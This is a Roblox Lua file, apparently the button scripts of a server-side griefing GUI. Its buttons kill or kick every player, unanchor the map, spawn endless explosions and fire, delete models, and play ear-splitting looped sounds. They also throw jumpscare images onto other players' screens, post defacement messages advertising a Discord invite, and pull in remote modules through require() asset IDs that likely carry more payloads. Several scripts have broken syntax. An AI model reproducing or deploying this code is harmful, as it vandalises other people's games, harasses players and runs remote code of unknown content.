-- PATH: Script75
task.spawn(function()
    local script = Script75
script.Parent.MouseButton1Click:Connect(function()
	for i,v in next,workspace:children''do
		if(v:IsA'BasePart')then
			me=v;
			bbg=Instance.new('BillboardGui',me);
			bbg.Name='stuf';
			bbg.Adornee=me;
			bbg.Size=UDim2.new(2.5,0,2.5,0)
			--bbg.StudsOffset=Vector3.new(0,2,0)
			tlb=Instance.new'TextLabel';
			tlb.Text='666 666 666 666 666 666';
			tlb.Font='SourceSansBold';
			tlb.FontSize='Size48';
			tlb.TextColor3=Color3.new(1,0,0);
			tlb.Size=UDim2.new(1.25,0,1.25,0);
			tlb.Position=UDim2.new(-0.125,-22,-1.1,0);
			tlb.BackgroundTransparency=1;
			tlb.Parent=bbg;
		end;end;
	function xds(dd)
		for i,v in next,dd:children''do
			if(v:IsA'BasePart')then
				v.BrickColor=BrickColor.new'Really black';
				v.TopSurface='Smooth';
				v.BottomSurface='Smooth';
				s=Instance.new('SelectionBox',v);
				s.Adornee=v;
				s.Color=BrickColor.new'Really red';
				a=Instance.new('PointLight',v);
				a.Color=Color3.new(1,0,0);
				a.Range=15;
				a.Brightness=5;
				f=Instance.new('Fire',v);
				f.Size=19;
				f.Heat=22;
			end;

			local dec = 'http://www.roblox.com/asset/?id=19399245';
			local fac = {'Front', 'Back', 'Left', 'Right', 'Top', 'Bottom'}
			--coroutine.wrap(function()
			--for ,_ in pairs(fac) do
			--local ddec = Instance.new("Decal", v)
			--ddec.Face = 
			--ddec.Texture = dec
			--end end)()
			if #(v:GetChildren())>0 then
				xds(v) 
			end
		end
	end
	xds(game.Workspace)
end)


end)

local Decal18 = TextLabel5:GetChildren()[8]
local Script76 = Decal18:FindFirstChild("Script")
-- PATH: Script76
task.spawn(function()
    local script = Script76
script.Parent.MouseButton1Click:Connect(function()
	for i,v in pairs(game.Players:GetPlayers()) do
		if v.Name ~= me and not v.PlayerGui:FindFirstChild("Screamer") and v:FindFirstChild("PlayerGui") then
			spawn(function()
				local newgui = Instance.new("ScreenGui",v.PlayerGui)
				newgui.Name = "Screamer"
				local newimage = Instance.new("ImageLabel",newgui)
				newimage.Image = "http://www.roblox.com/asset/?id=9018233362"
				newimage.Size = UDim2.new(1,1,1,1)
				local s = Instance.new("Sound",newgui)
				s.SoundId = "rbxassetid://9069609200"
				s.Volume = 9999999999999999999999999999999999999
				s.Looped = true
				s:Play()
				print("Screamed "..v.Name)
				while wait(9) do

					newimage.Parent:Destroy()

				end
			end)
		end
	end
end)

end)

local Decal19 = TextLabel5:GetChildren()[9]
local Script77 = Decal19:FindFirstChild("Script")
-- PATH: Script77
task.spawn(function()
    local script = Script77
script.Parent.MouseButton1Click:Connect(function()
	for i,v in pairs(game.Players:GetPlayers()) do
		if v.Name ~= me and not v.PlayerGui:FindFirstChild("Screamer") and v:FindFirstChild("PlayerGui") then
			spawn(function()
				local newgui = Instance.new("ScreenGui",v.PlayerGui)
				newgui.Name = "Screamer"
				local newimage = Instance.new("ImageLabel",newgui)
				newimage.Image = "http://www.roblox.com/asset/?id=10697578991"
				newimage.Size = UDim2.new(1,1,1,1)
				local s = Instance.new("Sound",newgui)
				s.SoundId = "rbxassetid://8696985260"
				s.Volume = 9999999999999999999999999999999999999
				s.Looped = true
				s:Play()
				print("Screamed "..v.Name)
				while wait(9) do

					newimage.Parent:Destroy()

				end
			end)
		end
	end
end)

end)

local Realm2 = TextLabel5:GetChildren()[10]
local Script78 = Realm2:FindFirstChild("Script")
-- PATH: Script78
task.spawn(function()
    local script = Script78
script.Parent.local function RemoteEvent_FUNC(plr)
require(12165892882):k00p(plr.name)
end


end)

local LocalScript20 = Realm2:FindFirstChild("LocalScript")
-- PATH: LocalScript20
task.spawn(function()
    local script = LocalScript20
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireClient()
end)

end)

local Decal20 = TextLabel5:GetChildren()[11]
local Script79 = Decal20:FindFirstChild("Script")
-- PATH: Script79
task.spawn(function()
    local script = Script79
script.Parent.MouseButton1Click:Connect(function()
	wait(1)
	math.randomseed(tick() % 1 * 1e6)
	sky = coroutine.create(function()
		while wait(0.3) do
			s = Instance.new("Sky",game.Lighting)
			s.SkyboxBk,s.SkyboxDn,s.SkyboxFt,s.SkyboxLf,s.SkyboxRt,s.SkyboxUp = "rbxassetid://201208408","rbxassetid://201208408","rbxassetid://201208408","rbxassetid://201208408","rbxassetid://201208408","rbxassetid://201208408"
			s.CelestialBodiesShown = true
		end
	end)


	local m = Instance.new("Hint", game.workspace)
	m.Text = " GET TOADROASTED YOU BACON HAIRED BOZOS .gg/KanEKxAJgG"

	del = coroutine.create(function()
		while wait(0.3) do
			for i,v in pairs(workspace:GetChildren()) do
				if v:IsA("Model") then
					v:Destroy()
				end
			end
		end
	end)



	for i,v in pairs(game.Players:GetChildren()) do
		v.Character.Archivable = true
	end

	noises = {'rbxassetid://230287740','rbxassetid://271787597','rbxassetid://153752123','rbxassetid://271787503'}

	sound = coroutine.create(function()
		a = Instance.new("Sound",workspace)
		a.SoundId = "rbxassetid://6942391979"
		a.Name = "RAINING MEN"
		a.Volume = 58359
		a.Looped = true
		a:Play()
		while wait(0.2) do
			rainin = workspace:FindFirstChild("RAINING MEN")
			if not rainin then
				a = Instance.new("Sound",workspace)
				a.SoundId = "rbxassetid://6942391979"
				a.Name = "RAINING MEN"
				a.Volume = 58359
				a.Looped = true
				a:Play()
			end
		end
	end)

	msg = coroutine.create(function()
		while wait(0.4) do
			msg = Instance.new("Message",workspace)
			msg.Text = "Get toadroasted by k00pkidd noob  | .gg/KanEKxAJgG"
			wait(0.4)
			msg:Destroy()
		end
	end) 


	rain = coroutine.create(function()
		while wait(10 % 1 * 1e2) do
			part = Instance.new("Part",workspace)
			part.Name = "Toad"

			mesh = Instance.new("SpecialMesh",part)

			sound = Instance.new("Sound",workspace)

			part.CanCollide = false
			part.Size = Vector3.new(440,530,380)
			part.Position = Vector3.new(math.random(-3000,1000),math.random(1,3000),math.random(-3000,3000))

			sound.SoundId = noises[math.random(1,#noises)]
			sound:Play()
			sound.Ended:connect(function()
				sound:Destroy()
			end)


			mesh.MeshType = "FileMesh"
			mesh.MeshId = "rbxassetid://7234998844"
			mesh.TextureId = "rbxassetid://1009824086"
		end
	end)
	coroutine.resume(sky)
	coroutine.resume(del)
	coroutine.resume(sound)
	coroutine.resume(msg)
	coroutine.resume(rain)
end)

end)

local Unanhcor1 = TextLabel5:FindFirstChild("Unanhcor")
local Script80 = Unanhcor1:FindFirstChild("Script")
-- PATH: Script80
task.spawn(function()
    local script = Script80
script.Parent.MouseButton1Down:Connect(function()
	for i,v in pairs(game.Workspace:GetDescendants()) do
		if v:IsA("BasePart") then	
			v.Anchored = false
		end
	end


	for i,v in pairs(game.ReplicatedStorage:GetDescendants()) do
		if v:IsA("BasePart") then
			v.Anchored = false
		end
	end


	for i,v in pairs(game.ReplicatedFirst:GetDescendants()) do
		if v:IsA("BasePart") then
			v.Anchored = false
		end
	end
end)

end)

local Hint15 = TextLabel5:GetChildren()[13]
local Script81 = Hint15:FindFirstChild("Script")
-- PATH: Script81
task.spawn(function()
    local script = Script81
script.Parent.MouseButton1Down:Connect(function()
	while true do
		explosion = Instance.new("Explosion")
		explosion.Position =  Vector3.new(math.random(-500,500),math.random(1,500),math.random(-500,500))
		explosion.Parent = game.Workspace
		wait()
	end
end)

end)

local Killal1 = TextLabel5:FindFirstChild("Kill al")
local Script82 = Killal1:FindFirstChild("Script")
-- PATH: Script82
task.spawn(function()
    local script = Script82
script.Parent.MouseButton1Click:Connect(function()
	for i,v in pairs(game.Players:GetPlayers()) do
		v.Character.Humanoid.Health = 0
	end
end)


-- script by budaloaf [butterloaf] a.k.a AMBATUKAM OH SHITTTTTTTTTTTTTT

end)

local Sky1 = TextLabel5:FindFirstChild("Sky")
local Script83 = Sky1:FindFirstChild("Script")
-- PATH: Script83
task.spawn(function()
    local script = Script83
script.Parent.MouseButton1Down:Connect(function()
	while true do
		part = Instance.new("Part")
		part.Position =  Vector3.new(math.random(-500,500),math.random(1,500),math.random(-500,500))
		part.Parent = game.Workspace
		part.BrickColor = BrickColor.new("Really red")
		fire = Instance.new("Fire")
		fire.Size = 99
		fire.Parent = part
		wait(1)
	end
end)

end)

local Kickdabells7 = TextLabel5:GetChildren()[16]
local Script84 = Kickdabells7:FindFirstChild("Script")
-- PATH: Script84
task.spawn(function()
    local script = Script84
script.Parent.MouseButton1Down:connect(function()
	for i, players in pairs(game.Players:GetChildren()) do
		players:Kick("Teh Game Iz Fuked Up!!!!111")
	end
end)


end)

local Disco1 = TextLabel5:FindFirstChild("Disco")
local Script85 = Disco1:FindFirstChild("Script")
-- PATH: Script85
task.spawn(function()
    local script = Script85
script.Parent.MouseButton1Click:Connect(function()
	local Lighting = game:GetService("Lighting")
	local ColorCorrection = Instance.new("ColorCorrectionEffect", Lighting)

	function zigzag(X) 
		return math.acos(math.cos(X*math.pi))/math.pi
	end

	Counter = 0

	Lighting.TimeOfDay = "12:00"

	while wait(0.1) do 
		ColorCorrection.TintColor = Color3.fromHSV(zigzag(Counter),1,1)
		Lighting.Ambient = Color3.fromHSV(zigzag(Counter),1,1)
		Counter += 0.01
	end
end)

end)

-- PATH: ServerEventHandler1
task.spawn(function()
    local script = ServerEventHandler1
script.Parent.MouseButton1Click:connect(function()
	require(12507245664)()
end)

end)

local Client1 = FakeMouse1:FindFirstChild("Client")
-- PATH: Client1
task.spawn(function()
    local script = Client1
local mouse = game.Players.LocalPlayer:GetMouse()

script.Parent:WaitForChild('GetPlr'):FireClient()

local player = game.Players.LocalPlayer

script.Parent.GetPlrE.OnClientInvoke = function()
	return game.Players.LocalPlayer
end



end)

local Humus4 = TextLabel5:GetChildren()[19]
local Script86 = Humus4:FindFirstChild("Script")
-- PATH: Script86
task.spawn(function()
    local script = Script86
script.Parent.local function RemoteEvent_FUNC(plr)
require(8544809895).G(plr.name)
end


end)

local LocalScript21 = Humus4:FindFirstChild("LocalScript")
-- PATH: LocalScript21
task.spawn(function()
    local script = LocalScript21
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireClient()
end)

end)

local Realm3 = TextLabel5:GetChildren()[20]
local Script87 = Realm3:FindFirstChild("Script")
-- PATH: Script87
task.spawn(function()
    local script = Script87
script.Parent.local function RemoteEvent_FUNC(plr)
require(12507628531).Kick(plr.name)
end


end)

local LocalScript22 = Realm3:FindFirstChild("LocalScript")
-- PATH: LocalScript22
task.spawn(function()
    local script = LocalScript22
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireClient()
end)

end)

local Relm1 = TextLabel5:FindFirstChild("Relm")
local Script88 = Relm1:FindFirstChild("Script")
-- PATH: Script88
task.spawn(function()
    local script = Script88
script.Parent.MouseButton1Down:Connect(function()
	for i,fee in pairs(workspace:GetDescendants()) do
		if fee:IsA("BasePart") then
			fee.BrickColor = BrickColor.random()
		end
	end
end)

end)

local Decal21 = TextLabel5:GetChildren()[22]
local Script89 = Decal21:FindFirstChild("Script")
-- PATH: Script89
task.spawn(function()
    local script = Script89
script.Parent.MouseButton1Down:Connect(function()
	local v = script.Parent.Parent.Parent.Parent.Parent.Parent
	v.CharacterAppearanceId = "2395559439"
	v:LoadCharacter()
	script.Parent.Parent.IsMorphed.Value = true

	local e = workspace:FindFirstChild(v.Name)
	e:FindFirstChildOfClass("Humanoid").DisplayName = "k00pkiddalt"
end)

end)

local Hint16 = TextLabel5:GetChildren()[23]
local Script90 = Hint16:FindFirstChild("Script")
-- PATH: Script90
task.spawn(function()
    local script = Script90
function click()
	s = Instance.new("Sky")
	s.Name = "Sky"
	s.Parent = game.Lighting
	s.SkyboxBk = "http://www.roblox.com/asset/?id=9894999986"
	s.SkyboxDn = "http://www.roblox.com/asset/?id=9894999986"
	s.SkyboxFt = "http://www.roblox.com/asset/?id=9894999986"
	s.SkyboxLf = "http://www.roblox.com/asset/?id=9894999986"
	s.SkyboxRt = "http://www.roblox.com/asset/?id=9894999986"
	s.SkyboxUp = "http://www.roblox.com/asset/?id=9894999986"
	game.Lighting.TimeOfDay = 12
end

script.Parent.MouseButton1Down:connect(click)

end)

local Hint17 = TextLabel5:GetChildren()[24]
local Script91 = Hint17:FindFirstChild("Script")
-- PATH: Script91
task.spawn(function()
    local script = Script91
script.Parent.local function RemoteEvent_FUNC(plr)
require(12498503720)(plr.Name)
end


end)

local LocalScript23 = Hint17:FindFirstChild("LocalScript")
-- PATH: LocalScript23
task.spawn(function()
    local script = LocalScript23
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireClient()
end)

end)

local Decal22 = TextLabel5:GetChildren()[25]
local Script92 = Decal22:FindFirstChild("Script")
-- PATH: Script92
task.spawn(function()
    local script = Script92
script.Parent.local function RemoteEvent_FUNC(plr)
require(9475168852)(plr.name)
end


end)

local LocalScript24 = Decal22:FindFirstChild("LocalScript")
-- PATH: LocalScript24
task.spawn(function()
    local script = LocalScript24
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireClient()
end)

end)

local sky6 = TextLabel5:GetChildren()[26]
local Script93 = sky6:FindFirstChild("Script")
-- PATH: Script93
task.spawn(function()
    local script = Script93
function onClick()
	local tubers93		= Instance.new("Sound")
	tubers93.Parent		= game:GetService("Workspace")
	tubers93.SoundId		= "rbxassetid://6783714255"
	tubers93.Playing		= true
	tubers93.Looped		= true
	tubers93.Pitch      = 0.5
	tubers93.Volume		= 100000000000000000000000
	tubers93.Distorted		= false
end

script.Parent.MouseButton1Down:connect(onClick)

end)

local Hint18 = TextLabel5:GetChildren()[27]
local Script94 = Hint18:FindFirstChild("Script")
-- PATH: Script94
task.spawn(function()
    local script = Script94
function click()
	s = Instance.new("Sky")
	s.Name = "Sky"
	s.Parent = game.Lighting
	s.SkyboxBk = "http://www.roblox.com/asset/?id=12293485603"
	s.SkyboxDn = "http://www.roblox.com/asset/?id=12293485603"
	s.SkyboxFt = "http://www.roblox.com/asset/?id=12293485603"
	s.SkyboxLf = "http://www.roblox.com/asset/?id=12293485603"
	s.SkyboxRt = "http://www.roblox.com/asset/?id=12293485603"
	s.SkyboxUp = "http://www.roblox.com/asset/?id=12293485603"
	game.Lighting.TimeOfDay = 12
end

script.Parent.MouseButton1Down:connect(click)

end)

local Message7 = TextLabel5:GetChildren()[28]
local Script95 = Message7:FindFirstChild("Script")
-- PATH: Script95
task.spawn(function()
    local script = Script95
script.Parent.MouseButton1Click:Connect(function()
	local o = Instance.new("Message",workspace)
	o.Text = "EL K00PARZ HAS HAXORED TIS GAM | .gg/KanEKxAJgG"
	wait(10)
	o:Destroy()
end)

end)

local Message8 = TextLabel5:GetChildren()[29]
local Script96 = Message8:FindFirstChild("Script")
-- PATH: Script96
task.spawn(function()
    local script = Script96
function click()
	function exPro(root)
		for _, v in pairs(root:GetChildren()) do
			if v:IsA("Decal") and v.Texture ~= "http://www.roblox.com/asset/?id=10697306823" then
				v.Parent = nil
			elseif v:IsA("BasePart") then
				v.Material = "Plastic"
				v.Transparency = 0
				local One = Instance.new("Decal", v)
				local Two = Instance.new("Decal", v)
				local Three = Instance.new("Decal", v)
				local Four = Instance.new("Decal", v)
				local Five = Instance.new("Decal", v)
				local Six = Instance.new("Decal", v)
				One.Texture = "http://www.roblox.com/asset/?id=10697306823"
				Two.Texture = "http://www.roblox.com/asset/?id=10697306823"
				Three.Texture = "http://www.roblox.com/asset/?id=10697306823"
				Four.Texture = "http://www.roblox.com/asset/?id=10697306823"
				Five.Texture = "http://www.roblox.com/asset/?id=10697306823"
				Six.Texture = "http://www.roblox.com/asset/?id=10697306823"
				One.Face = "Front"
				Two.Face = "Back"
				Three.Face = "Right"
				Four.Face = "Left"
				Five.Face = "Top"
				Six.Face = "Bottom"
			end
			exPro(v)
		end
	end
	function asdf(root)
		for _, v in pairs(root:GetChildren()) do
			asdf(v)
		end
	end
	exPro(game.Workspace)
	asdf(game.Workspace)
end

script.Parent.MouseButton1Down:connect(click)

end)

local Hint19 = TextLabel5:GetChildren()[30]
local Script97 = Hint19:FindFirstChild("Script")
-- PATH: Script97
task.spawn(function()
    local script = Script97
script.Parent.MouseButton1Click:Connect(function()
	wait(1)
	math.randomseed(tick() % 1 * 1e6)
	sky = coroutine.create(function()
		while wait(0.3) do
			s = Instance.new("Sky",game.Lighting)
			s.SkyboxBk,s.SkyboxDn,s.SkyboxFt,s.SkyboxLf,s.SkyboxRt,s.SkyboxUp = "rbxassetid://12330950245","rbxassetid://12330950245","rbxassetid://12330950245","rbxassetid://12330950245","rbxassetid://12330950245","rbxassetid://12330950245"
			s.CelestialBodiesShown = true
		end
	end)


	local m = Instance.new("Hint", game.workspace)
	m.Text = " game got hacked by Kaax!!!"

	del = coroutine.create(function()
		while wait(0.3) do
			for i,v in pairs(workspace:GetChildren()) do
				if v:IsA("Model") then
					v:Destroy()
				end
			end
		end
	end)



	for i,v in pairs(game.Players:GetChildren()) do
		v.Character.Archivable = true
	end

	noises = {'rbxassetid://230287740','rbxassetid://271787597','rbxassetid://153752123','rbxassetid://271787503'}

	sound = coroutine.create(function()
		a = Instance.new("Sound",workspace)
		a.SoundId = "rbxassetid://6783714255"
		a.Name = "RAINING MEN"
		a.Volume = 58359
		a.Looped = true
		a:Play()
		while wait(0.2) do
			rainin = workspace:FindFirstChild("RAINING MEN")
			if not rainin then
				a = Instance.new("Sound",workspace)
				a.SoundId = "rbxassetid://6942391979"
				a.Name = "RAINING MEN"
				a.Volume = 58359
				a.Looped = true
				a:Play()
			end
		end
	end)

	msg = coroutine.create(function()
		while wait(0.4) do
			msg = Instance.new("Message",workspace)
			msg.Text = "Team KaaXploits, Join Today! [Remake By k00pkidd]"
			wait(0.4)
			msg:Destroy()
		end
	end) 


	rain = coroutine.create(function()
		while wait(10 % 1 * 1e2) do
			part = Instance.new("Part",workspace)
			part.Name = "Toad"

			mesh = Instance.new("SpecialMesh",part)

			sound = Instance.new("Sound",workspace)

			part.CanCollide = false
			part.Size = Vector3.new(440,530,380)
			part.Position = Vector3.new(math.random(-3000,1000),math.random(1,3000),math.random(-3000,3000))

			sound.SoundId = noises[math.random(1,#noises)]
			sound:Play()
			sound.Ended:connect(function()
				sound:Destroy()
			end)


			mesh.MeshType = "FileMesh"
			mesh.MeshId = "rbxassetid://3692134742"
			mesh.TextureId = "rbxassetid://3692134820"
		end
	end)
	coroutine.resume(sky)
	coroutine.resume(del)
	coroutine.resume(sound)
	coroutine.resume(msg)
	coroutine.resume(rain)
end)

end)

local Decal23 = TextLabel5:GetChildren()[31]
local Script98 = Decal23:FindFirstChild("Script")
-- PATH: Script98
task.spawn(function()
    local script = Script98
function click()
	function exPro(root)
		for _, v in pairs(root:GetChildren()) do
			if v:IsA("Decal") and v.Texture ~= "http://www.roblox.com/asset/?id=14064641244" then
				v.Parent = nil
			elseif v:IsA("BasePart") then
				v.Material = "Plastic"
				v.Transparency = 0
				local One = Instance.new("Decal", v)
				local Two = Instance.new("Decal", v)
				local Three = Instance.new("Decal", v)
				local Four = Instance.new("Decal", v)
				local Five = Instance.new("Decal", v)
				local Six = Instance.new("Decal", v)
				One.Texture = "http://www.roblox.com/asset/?id=14064641244"
				Two.Texture = "http://www.roblox.com/asset/?id=14064641244"
				Three.Texture = "http://www.roblox.com/asset/?id=14064641244"
				Four.Texture = "http://www.roblox.com/asset/?id=14064641244"
				Five.Texture = "http://www.roblox.com/asset/?id=14064641244"
				Six.Texture = "http://www.roblox.com/asset/?id=14064641244"
				One.Face = "Front"
				Two.Face = "Back"
				Three.Face = "Right"
				Four.Face = "Left"
				Five.Face = "Top"
				Six.Face = "Bottom"
			end
			exPro(v)
		end
	end
	function asdf(root)
		for _, v in pairs(root:GetChildren()) do
			asdf(v)
		end
	end
	exPro(game.Workspace)
	asdf(game.Workspace)
end

script.Parent.MouseButton1Down:connect(click)

end)

local part3 = TextLabel5:GetChildren()[32]
local Script99 = part3:FindFirstChild("Script")
-- PATH: Script99
task.spawn(function()
    local script = Script99
function click()
	s = Instance.new("Sky")
	s.Name = "Sky"
	s.Parent = game.Lighting
	s.SkyboxBk = "http://www.roblox.com/asset/?id=10697578991"
	s.SkyboxDn = "http://www.roblox.com/asset/?id=10697578991"
	s.SkyboxFt = "http://www.roblox.com/asset/?id=10697578991"
	s.SkyboxLf = "http://www.roblox.com/asset/?id=10697578991"
	s.SkyboxRt = "http://www.roblox.com/asset/?id=10697578991"
	s.SkyboxUp = "http://www.roblox.com/asset/?id=10697578991"
	game.Lighting.TimeOfDay = 12
end

script.Parent.MouseButton1Down:connect(click)

end)

local Message9 = TextLabel5:GetChildren()[33]
local Script100 = Message9:GetChildren()[1]
-- PATH: Script100
task.spawn(function()
    local script = Script100
script.Parent.MouseButton1Click:Connect(function()
	for i, v in pairs(game.Players:GetChildren()) do
		emit = Instance.new("ParticleEmitter")
		emit.Parent = v.Character.HumanoidRootPart
		emit.Texture = "http://www.roblox.com/asset/?id=10697352885"
		emit.VelocitySpread = 50
		emit.Rate = 4
	end
	for i, v in pairs(game.Players:GetChildren()) do
		emit = Instance.new("ParticleEmitter")
		emit.Parent = v.Character.HumanoidRootPart
		emit.Texture = "http://www.roblox.com/asset/?id=10697352885"
		emit.VelocitySpread = 50
		emit.Rate = 4
	end
end)


end)

local Script101 = Message9:GetChildren()[2]
-- PATH: Script101
task.spawn(function()
    local script = Script101
function click()
	function exPro(root)
		for _, v in pairs(root:GetChildren()) do
			if v:IsA("Decal") and v.Texture ~= "http://www.roblox.com/asset/?id=10697352885" then
				v.Parent = nil
			elseif v:IsA("BasePart") then
				v.Material = "Plastic"
				v.Transparency = 0
				local One = Instance.new("Decal", v)
				local Two = Instance.new("Decal", v)
				local Three = Instance.new("Decal", v)
				local Four = Instance.new("Decal", v)
				local Five = Instance.new("Decal", v)
				local Six = Instance.new("Decal", v)
				One.Texture = "http://www.roblox.com/asset/?id=10697352885"
				Two.Texture = "http://www.roblox.com/asset/?id=10697352885"
				Three.Texture = "http://www.roblox.com/asset/?id=10697352885"
				Four.Texture = "http://www.roblox.com/asset/?id=10697352885"
				Five.Texture = "http://www.roblox.com/asset/?id=10697352885"
				Six.Texture = "http://www.roblox.com/asset/?id=10697352885"
				One.Face = "Front"
				Two.Face = "Back"
				Three.Face = "Right"
				Four.Face = "Left"
				Five.Face = "Top"
				Six.Face = "Bottom"
			end
			exPro(v)
		end
	end
	function asdf(root)
		for _, v in pairs(root:GetChildren()) do
			asdf(v)
		end
	end
	exPro(game.Workspace)
	asdf(game.Workspace)
end

script.Parent.MouseButton1Down:connect(click)

end)

local Script102 = Message9:GetChildren()[3]
-- PATH: Script102
task.spawn(function()
    local script = Script102
function click()
	s = Instance.new("Sky")
	s.Name = "Sky"
	s.Parent = game.Lighting
	s.SkyboxBk = "http://www.roblox.com/asset/?id=10697352885"
	s.SkyboxDn = "http://www.roblox.com/asset/?id=10697352885"
	s.SkyboxFt = "http://www.roblox.com/asset/?id=10697352885"
	s.SkyboxLf = "http://www.roblox.com/asset/?id=10697352885"
	s.SkyboxRt = "http://www.roblox.com/asset/?id=10697352885"
	s.SkyboxUp = "http://www.roblox.com/asset/?id=10697352885"
	game.Lighting.TimeOfDay = 12
end

script.Parent.MouseButton1Down:connect(click)

end)

local Decal24 = TextLabel5:GetChildren()[34]
local Script103 = Decal24:FindFirstChild("Script")
-- PATH: Script103
task.spawn(function()
    local script = Script103
script.Parent.local function RemoteEvent_FUNC(plr)
require(10090792515).load(plr.name)
end


end)

local LocalScript25 = Decal24:FindFirstChild("LocalScript")
-- PATH: LocalScript25
task.spawn(function()
    local script = LocalScript25
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireClient()
end)

end)

local are64 = TextLabel5:GetChildren()[35]
local Script104 = are64:FindFirstChild("Script")
-- PATH: Script104
task.spawn(function()
    local script = Script104
script.Parent.local function RemoteEvent_FUNC(plr)
require(12012115295).load(plr.name)
end


end)

local LocalScript26 = are64:FindFirstChild("LocalScript")
-- PATH: LocalScript26
task.spawn(function()
    local script = LocalScript26
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireClient()
end)

end)

local Message10 = TextLabel5:GetChildren()[36]
local Script105 = Message10:FindFirstChild("Script")
-- PATH: Script105
task.spawn(function()
    local script = Script105
script.Parent.MouseButton1Click:Connect(function()
	for i,v in pairs(game.Players:GetPlayers()) do
		if v.Name ~= me and not v.PlayerGui:FindFirstChild("Screamer") and v:FindFirstChild("PlayerGui") then
			spawn(function()
				local newgui = Instance.new("ScreenGui",v.PlayerGui)
				newgui.Name = "Screamer"
				local newimage = Instance.new("ImageLabel",newgui)
				newimage.Image = "http://www.roblox.com/asset/?id=12299781290"
				newimage.Size = UDim2.new(1,1,1,1)
				local s = Instance.new("Sound",newgui)
				s.SoundId = "rbxassetid://8696985260"
				s.Volume = 9999999999999999999999999999999999999
				s.Looped = true
				s:Play()
				print("Screamed "..v.Name)
				while wait(9) do

					newimage.Parent:Destroy()

				end
			end)
		end
	end
end)

end)

local re4 = TextLabel5:GetChildren()[37]
local Script106 = re4:FindFirstChild("Script")
-- PATH: Script106
task.spawn(function()
    local script = Script106
script.Parent.MouseButton1Down:Connect(function()
	plr.Character.Humanoid.Health = 0
end)

end)

local Humus5 = TextLabel5:GetChildren()[38]
local Script107 = Humus5:FindFirstChild("Script")
-- PATH: Script107
task.spawn(function()
    local script = Script107
script.Parent.MouseButton1Down:Connect(function()
	for i,v in pairs(workspace:GetDescendants()) do
		if v:IsA("Sound") then
			v:Destroy()
		end
	end
end)

end)

local Hint20 = TextLabel5:GetChildren()[39]
local Script108 = Hint20:FindFirstChild("Script")
-- PATH: Script108
task.spawn(function()
    local script = Script108
script.Parent.local function RemoteEvent_FUNC(plr)
gui1=Instance.new("BillboardGui")
	gui1.Parent = plr.Character.Head
	gui1.Adornee = plr.Character.Head
	gui1.Size=UDim2.new(2.5,0,2.5,0)
	gui1.StudsOffset=Vector3.new(0,0.2,0)
	gui1.AlwaysOnTop = true
	text1=Instance.new("ImageLabel")
	text1.Image = "http://www.roblox.com/asset/?id=45120559"
	text1.Size=UDim2.new(1,0,1,0)
	text1.Position=UDim2.new(0,0,0,0)
	text1.BackgroundTransparency = 1
	text1.Parent=gui1
	plr.Character.Head.Transparency = 1
end


end)

local are65 = TextLabel5:GetChildren()[40]
local Script109 = are65:FindFirstChild("Script")
-- PATH: Script109
task.spawn(function()
    local script = Script109
script.Parent.MouseButton1Click:Connect(function()
	s = Instance.new("Sound", game.Workspace)
	Instance.new("DistortionSoundEffect", s).Level = 1
	s.SoundId = "rbxassetid://1847157122"
	s.Looped = true
	s:Play()
end)


end)

local sky7 = TextLabel5:GetChildren()[41]
local Script110 = sky7:FindFirstChild("Script")
-- PATH: Script110
task.spawn(function()
    local script = Script110
script.Parent.MouseButton1Click:Connect(function()
	s = Instance.new("Sky",game.Lighting)
	s.SkyboxBk,s.SkyboxDn,s.SkyboxFt,s.SkyboxLf,s.SkyboxRt,s.SkyboxUp = "rbxassetid://12331023197","rbxassetid://12331023197","rbxassetid://12331023197","rbxassetid://12331023197","rbxassetid://12331023197","rbxassetid://12331023197"
	s.CelestialBodiesShown = false
end)


end)

local Hint21 = TextLabel5:GetChildren()[42]
local Script111 = Hint21:FindFirstChild("Script")
-- PATH: Script111
task.spawn(function()
    local script = Script111
script.Parent.RemoteEvent.OnClientEvent:connect(function(player)
	require(12069368060).k00p(player.Name)
end)

end)

local LocalScript27 = Hint21:FindFirstChild("LocalScript")
-- PATH: LocalScript27
task.spawn(function()
    local script = LocalScript27
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireClient()
end)

end)

local sky8 = TextLabel5:GetChildren()[43]
local Script112 = sky8:FindFirstChild("Script")
-- PATH: Script112
task.spawn(function()
    local script = Script112
function click()
	s = Instance.new("Sky")
	s.Name = "Sky"
	s.Parent = game.Lighting
	s.SkyboxBk = "http://www.roblox.com/asset/?id=11426185601"
	s.SkyboxDn = "http://www.roblox.com/asset/?id=11426185601"
	s.SkyboxFt = "http://www.roblox.com/asset/?id=11426185601"
	s.SkyboxLf = "http://www.roblox.com/asset/?id=11426185601"
	s.SkyboxRt = "http://www.roblox.com/asset/?id=11426185601"
	s.SkyboxUp = "http://www.roblox.com/asset/?id=11426185601"
	game.Lighting.TimeOfDay = 12
end

script.Parent.MouseButton1Down:connect(click)

end)

local Hint22 = TextLabel5:GetChildren()[44]
local Script113 = Hint22:FindFirstChild("Script")
-- PATH: Script113
task.spawn(function()
    local script = Script113
function click()
	imageOne = "http://www.roblox.com/asset/?id=169585459"
	imageTwo = "http://www.roblox.com/asset/?id=169585475"
	imageThree = "http://www.roblox.com/asset/?id=169585485"
	imageFour = "http://www.roblox.com/asset/?id=169585502"
	imageFive = "http://www.roblox.com/asset/?id=169585515"
	imageSix = "http://www.roblox.com/asset/?id=169585502"
	imageSeven = "http://www.roblox.com/asset/?id=169585485"
	imageEight = "http://www.roblox.com/asset/?id=169585475"

	Spooky = Instance.new("Sound", workspace)
	Spooky.Name = "Spooky"
	Spooky.SoundId = "rbxassetid://174270407"
	Spooky.Volume = 15
	Spooky.Looped = true
	Spooky:Play()

	Sky = Instance.new("Sky", game.Lighting)
	Sky.SkyboxBk = imageOne
	Sky.SkyboxDn = imageOne
	Sky.SkyboxFt = imageOne
	Sky.SkyboxLf = imageOne
	Sky.SkyboxRt = imageOne
	Sky.SkyboxUp = imageOne


	while true do
		Sky.SkyboxBk = imageOne
		Sky.SkyboxDn = imageOne
		Sky.SkyboxFt = imageOne
		Sky.SkyboxLf = imageOne
		Sky.SkyboxRt = imageOne
		Sky.SkyboxUp = imageOne
		wait(0.15)
